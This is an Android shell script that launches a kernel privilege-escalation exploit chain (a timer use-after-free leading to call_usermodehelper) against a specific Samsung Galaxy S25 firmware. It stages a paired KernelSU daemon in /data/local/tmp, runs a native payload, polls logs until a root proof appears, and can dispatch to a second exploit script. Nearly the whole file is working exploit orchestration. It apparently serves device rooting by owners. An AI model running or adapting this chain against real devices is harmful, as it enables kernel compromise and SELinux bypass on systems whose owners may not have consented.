#!/system/bin/sh
# SPDX-License-Identifier: MIT
# Based on CVE-2026-98260 app flow by woshigenm <woshigenm@gmail.com>.
# Samsung Galaxy S25 kernel 6.6.127.  The exploit stage is the Root My Galaxy
# SamTimer chain (timer UAF -> pipe R/W -> fake work -> call_usermodehelper ->
# uhexec -> KSud late-load) for pa3q-S9380ZHSFDZL1.  Only managers with a
# published paired ksud (KernelSU, KernelSU Next, BakaSU/ReSukiSU) are allowed.
# Adapted for Shunyung Wang, 2026.
set -u
D=$(cd "$(dirname "$0")" && pwd)

# Exploit dispatcher: 98260 (default) or 99491 (Wacom HID UAF, OneSU only).
if [ "${CVE_EXPLOIT_MODE:-98260}" = "99491" ]; then
    exec sh "$D/run_99491.sh" "$@"
fi

BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
[ -n "$BOOT_ID" ] || BOOT_ID=unknown
PARKED="$D/PARKED"

# A parked launcher holds a stale timer zombie.  Reaping it panics the kernel,
# so a new run in the same boot must be refused.  After a real reboot the
# marker is stale and can be removed.
if [ -f "$PARKED" ]; then
    if [ "$(cat "$PARKED")" = "$BOOT_ID" ]; then
        echo "FAIL=parked_zombie (same boot has a held stale timer; reboot is required)"
        exit 1
    fi
    rm -f "$PARKED"
fi

SO="${1:-}"
if [ -f "$D/libmagicroot.so" ]; then
    SO="$D/libmagicroot.so"
fi
if [ -z "$SO" ] || [ ! -f "$SO" ]; then
    echo "FAIL=missing_native_lib"
    exit 1
fi
chmod 755 "$D/magicroot" 2>/dev/null
if [ ! -x "$D/magicroot" ]; then
    echo "FAIL=missing_launcher"
    exit 1
fi

export CVE_SO="$SO"
export CVE_ROOT_SCRIPT="$D/root_stage.sh"
echo "CVE-2026-98260 uid=$(id -u) selinux=$(getenforce) kernel=$(uname -r) so=$SO"
echo "author=Shunyung Wang"

# A module loaded by another path.  If its userspace is already installed,
# reuse it; if shell su is unavailable, try the GRANT_ROOT bootstrap once.
if grep -q '^kernelsu ' /proc/modules; then
    echo "[ksu] module already live; probe existing userspace"
    if ! "$D/magicroot" --check; then
        echo "FAIL=precheck"
        exit 1
    fi
    OUT=$(su -c id 2>&1)
    rc=$?
    echo "$OUT"
    if [ "$rc" -eq 0 ] && echo "$OUT" | grep -q 'u:r:ksu:s0'; then
        echo DONE
        exit 0
    fi
    echo "[ksu] shell su unavailable; trying GRANT_ROOT bootstrap"
    if "$D/magicroot" ksugrant; then
        OUT=$(su -c id 2>&1)
        rc=$?
        echo "$OUT"
        if [ "$rc" -eq 0 ] && echo "$OUT" | grep -q 'u:r:ksu:s0'; then
            echo DONE
            exit 0
        fi
    fi
    echo "FAIL=su_unavailable (GRANT_ROOT bootstrap failed; module may lack"
    echo " allow_shell=1, or /data/adb/ksud is missing)"
    exit 1
fi

# Find the installed SU manager.  CVE_MANAGER_PKG comes from the app selector:
# "auto" scans every supported manager, otherwise only the chosen package
# (plus its variants) is used.
ALL_MANAGERS="me.weishu.kernelsu me.weishu.kernelsu.pr \
com.rifsxd.ksunext com.rifsxd.ksunext.pr \
com.resukisu.resukisu com.resukisu.resukisu.pr org.bakasu.bakasu"
REQ_MGR="${CVE_MANAGER_PKG:-auto}"
if [ -z "$REQ_MGR" ] || [ "$REQ_MGR" = "auto" ]; then
    CANDIDATES="$ALL_MANAGERS"
else
    case "$REQ_MGR" in
        me.weishu.kernelsu|com.rifsxd.ksunext)
            CANDIDATES="$REQ_MGR $REQ_MGR.pr" ;;
        com.resukisu.resukisu)
            CANDIDATES="$REQ_MGR $REQ_MGR.pr org.bakasu.bakasu" ;;
        *)
            CANDIDATES="$REQ_MGR" ;;
    esac
fi
MGR=""
for p in $CANDIDATES; do
    APK=$(pm path "$p" 2>&1 | sed -n 's/^package://p' | head -1)
    [ -n "$APK" ] || continue
    MGR=$p
    break
done
if [ -z "$MGR" ]; then
    if [ "$REQ_MGR" = "auto" ]; then
        echo "FAIL=no_su_manager (install a supported SU manager APK first)"
    else
        echo "FAIL=manager_not_installed ($REQ_MGR)"
    fi
    exit 1
fi
export CVE_MANAGER_PKG="$MGR"
echo "[ksu] selected manager=$MGR"

MGR_VER=$(dumpsys package "$MGR" 2>/dev/null | sed -n 's/.*versionName=//p' | head -1)
[ -n "$MGR_VER" ] || MGR_VER=unknown

# Map the manager to a published Root My Galaxy paired ksud and require the
# exact paired manager version.
PAIRED_VER=""
KSUD_ASSET=""
MV=$(printf '%s' "$MGR_VER" | sed 's/^[vV]//')
case "$MGR" in
    me.weishu.kernelsu|me.weishu.kernelsu.pr)
        FLAVOR=ksu
        case "$MV" in
            3.3.1) PAIRED_VER=3.3.1
                   KSUD_ASSET="ksud-ksu-pa3q-S9380ZHSFDZL1-kdp" ;;
            3.3.2) PAIRED_VER=3.3.2
                   KSUD_ASSET="ksud-ksu332-pa3q-S9380ZHSFDZL1-kdp" ;;
            *)     PAIRED_VER="3.3.1 or 3.3.2" ;;
        esac ;;
    com.rifsxd.ksunext|com.rifsxd.ksunext.pr)
        FLAVOR=ksun
        PAIRED_VER=3.4.2
        KSUD_ASSET="ksud-ksun-pa3q-S9380ZHSFDZL1-kdp" ;;
    com.resukisu.resukisu|com.resukisu.resukisu.pr|org.bakasu.bakasu)
        FLAVOR=rsksu
        PAIRED_VER=4.2.0-rc3
        KSUD_ASSET="ksud-rsksu-pa3q-S9380ZHSFDZL1-kdp" ;;
    *)
        echo "[umh] manager $MGR is not in the Root My Galaxy paired list"
        echo "FAIL=unsupported_manager (install KernelSU v3.3.1/v3.3.2, KernelSU-Next v3.4.2, or BakaSU/ReSukiSU v4.2.0-rc3)"
        exit 1 ;;
esac
if [ "$MV" != "$PAIRED_VER" ]; then
    echo "[umh] manager version=$MGR_VER != paired ksud $PAIRED_VER"
    echo "FAIL=unsupported_manager_version (install the $PAIRED_VER manager for $FLAVOR)"
    exit 1
fi
echo "[umh] flavor=$FLAVOR manager=$MGR ver=$MGR_VER"
if [ ! -r "$D/$KSUD_ASSET" ]; then
    echo "FAIL=missing_paired_ksud ($KSUD_ASSET)"
    exit 1
fi
cp -f "$D/$KSUD_ASSET" /data/local/tmp/ksud-s25u-kdp || {
    echo "FAIL=stage_ksud"
    exit 1
}
# Samsung-patched late-load renames /data/local/tmp/.ksud-stage onto
# /data/adb/ksud before changing context.  Recreate it every run.
cp -f "$D/$KSUD_ASSET" /data/local/tmp/.ksud-stage || {
    echo "FAIL=stage_ksud_stage"
    exit 1
}
chmod 755 /data/local/tmp/ksud-s25u-kdp /data/local/tmp/.ksud-stage
echo "[ksu] paired ksud=$KSUD_ASSET (+ .ksud-stage)"

PAYLOAD="$D/cve-2026-98260-app.so"
if [ ! -r "$PAYLOAD" ]; then
    echo "FAIL=missing_payload ($PAYLOAD)"
    exit 1
fi

# The reference payload refuses a second run in one boot when its timer holder
# is still alive.  Surface that clearly before launching.
HOLDER=/data/local/tmp/w/rmg-umh-holder
if [ -f "$HOLDER" ]; then
    H_BOOT=$(awk '{print $1}' "$HOLDER" 2>/dev/null)
    H_PID=$(awk '{print $2}' "$HOLDER" 2>/dev/null)
    if [ "$H_BOOT" = "$BOOT_ID" ] && [ -n "$H_PID" ] && kill -0 "$H_PID" 2>/dev/null; then
        echo "FAIL=reboot_required (timer holder pid=$H_PID from this boot is still alive; reboot before another attempt)"
        exit 1
    fi
fi

META="$D/run-meta.log"
{
    echo "manager=$MGR"
    echo "version=$MGR_VER"
    echo "flavor=$FLAVOR"
    echo "paired_version=$PAIRED_VER"
    echo "boot_id=$BOOT_ID"
} > "$META" 2>/dev/null
PLOG="$D/payload.log"
: > "$PLOG"

# Keep a live snapshot on /sdcard so the log can be read even while the
# payload is still waiting (the app export can be blocked during a job).
ACTION_LOG=/data/local/tmp/w/umh-action.log
snapshot_logs() {
    {
        echo "===== run-meta.log ====="
        cat "$META" 2>/dev/null
        echo "===== raw payload.log ====="
        cat "$PLOG" 2>/dev/null
        echo "===== raw umh-action.log ====="
        echo "mtime=$(stat -c %Y "$ACTION_LOG" 2>/dev/null || echo missing) run_start=$START_TS"
        cat "$ACTION_LOG" 2>/dev/null
        echo "===== raw umh_action.sh ====="
        cat /data/local/tmp/w/umh_action.sh 2>/dev/null
    } > /sdcard/timeroot.log 2>/dev/null
}

export CVE98260_KSU_PACKAGE="$MGR"
# Root-executed logs from an earlier run may not be removable by the shell
# user (Enforcing SELinux), so never treat an old log as this run's result.
rm -f "$ACTION_LOG" "$D/run.log" /data/local/tmp/cve98260/life-worker.log 2>/dev/null
START_TS=$(date +%s)
echo "[umh] launching Root My Galaxy SamTimer payload flavor=$FLAVOR"
"$D/magicroot" payload "$PAYLOAD" "$MGR" "$PLOG" >/dev/null 2>&1 </dev/null &
launcher_pid=$!
ok=0
seen=0
tick=0
while :; do
    total=$(wc -l < "$PLOG" 2>/dev/null)
    [ -n "$total" ] || total=0
    if [ "$total" -gt "$seen" ]; then
        tail -n +$((seen + 1)) "$PLOG" | head -n $((total - seen))
        seen=$total
    fi
    snapshot_logs
    tick=$((tick + 1))
    if grep -q '^CVE98260_APP_ROOT_PROOF' "$PLOG"; then
        ok=1
        break
    fi
    # The reference payload keeps waiting for 600s when the UMH action
    # finished without loading the module.  Detect that and fail fast, but
    # only when umh-action.log was written by THIS run (mtime >= START_TS).
    if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null && [ -f "$ACTION_LOG" ]; then
        ACT_TS=$(stat -c %Y "$ACTION_LOG" 2>/dev/null || echo 0)
        if [ "$ACT_TS" -ge "$START_TS" ] && \
           grep -q '^outer_rc=' "$ACTION_LOG" 2>/dev/null; then
            sleep 2
            if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
                echo "[umh] UMH action finished without loading kernelsu"
                snapshot_logs
                ok=2
                break
            fi
        fi
    fi
    if ! kill -0 "$launcher_pid" 2>/dev/null; then
        total=$(wc -l < "$PLOG" 2>/dev/null)
        [ -n "$total" ] || total=0
        if [ "$total" -gt "$seen" ]; then
            tail -n +$((seen + 1)) "$PLOG" | head -n $((total - seen))
            seen=$total
        fi
        snapshot_logs
        break
    fi
    sleep 1
done
lrc=1
if [ "$ok" = 1 ]; then
    i=0
    while [ $i -lt 5 ] && kill -0 "$launcher_pid" 2>/dev/null; do
        i=$((i + 1))
        sleep 1
    done
    wait "$launcher_pid" 2>/dev/null
    lrc=$?
fi

if [ "$ok" = 1 ] && grep -q '^kernelsu ' /proc/modules; then
    echo "[umh] module live; probing su"
    OUT=$(su -c id 2>&1)
    rc=$?
    echo "su -c id: $OUT"
    if [ "$rc" -eq 0 ] && echo "$OUT" | grep -q 'u:r:ksu:s0'; then
        echo "[umh] su verified"
        echo "manager=$MGR"
        echo DONE
        exit 0
    fi
    echo "[umh] shell su probe failed rc=$rc; trying GRANT_ROOT bootstrap"
    if "$D/magicroot" ksugrant >/dev/null 2>&1; then
        OUT=$(su -c id 2>&1)
        rc=$?
        echo "su -c id: $OUT"
    fi
    echo "manager=$MGR"
    echo DONE
    exit 0
fi

snapshot_logs
echo "FAIL=payload (launcher_rc=$lrc)"
echo "--- run-meta ---"
cat "$META" 2>/dev/null
echo "--- payload.log tail ---"
tail -n 25 "$PLOG" 2>/dev/null
echo "--- umh-action.log tail ---"
tail -n 25 /data/local/tmp/w/umh-action.log 2>/dev/null
exit 1
